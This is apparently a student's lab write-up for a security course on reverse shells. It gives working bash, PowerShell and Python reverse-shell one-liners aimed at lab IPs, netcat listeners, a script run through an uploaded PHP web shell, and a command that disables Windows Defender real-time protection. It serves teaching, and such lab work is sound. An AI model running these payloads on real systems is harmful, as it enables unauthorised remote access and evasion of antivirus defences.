First I had to ssh into sec-335-rocky at 10.0.17.200 using FirstName.Lastname@cyber@ IP address in this case `_FirstName_._Lastname_@cyber@ 10.0.17.118` using my **cyber.local passwd**

on the kali vm I used the command `nc -nlvp _Port_` `nc -nlvp 4449` to listen for a connection

Using the command `/bin/bash -i >& /dev/tcp/_IPaddress_/_Port_ 0>&1` in this lab ==>
`/bin/bash -i >& /dev/tcp/10.0.17.118/4449 0>&1` This will grant the Kali vm remote access

_______________________
### Pippin connection

the script **al.sh** containing: `/bin/bash -i >& /dev/tcp/10.0.99.49/4449 0>&1` was created, `chmod 777 al.sh` (to give it permissions), this was then uploaded to Pippin using ftp.

once again `nc -nlvp 4449` was used to listen 
using a browser `http://10.0.5.25/upload/al.php?cmd=/bin/bash+al.sh` could be entered to execute the script or `curl -X GET "http://10.0.5.25/upload/al.php?cmd=./al.sh"` from the cmd line

___________________________
### Windows Reverse Shell

To do this same connection to the windows vm first do `nc -clvp 4449` in the kali vm

then in the windows cmd line run the bellow command ( ('10.0.17.118',4449) = ('IPaddress',port))

```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.118',4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; 
while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = 
(iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = 
([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```
to ensure that windows defender will not block this you can turn of windows defender from the settings: **start ==> Windows Security ==> Virus & Threat protection ==> Virus & Threat protection settings ==> Manage settings ==> Real=time protection = Off**
OR: `Set-MpPreference -DisableRealtimeMonitoring $true`

__________________________________________
### Python Reverse Shell
[Reverse Shell Cheat Sheet](https://highon.coffee/blog/reverse-shell-cheat-sheet/)

* run `nc -clvp 4449` on kali vm

* on sec335-rock input the command `python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.17.118",4449));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")'` This gives access to sec335-rocky from the kali box

**Reflection:**

This was an interesting lab that provided challenges while teaching us multiple ways to use Reverse Shells. For this lab I had to look back at the last lab to start which was a good way of incorporating what we have learned into what we are doing now. It was a rocky start getting situated to what needs to happen and a few times I found myself using the wrong ip by accident due to copying the provided examples without thinking but seeing how Reverse Shells can be done through several different methods was definitely cool.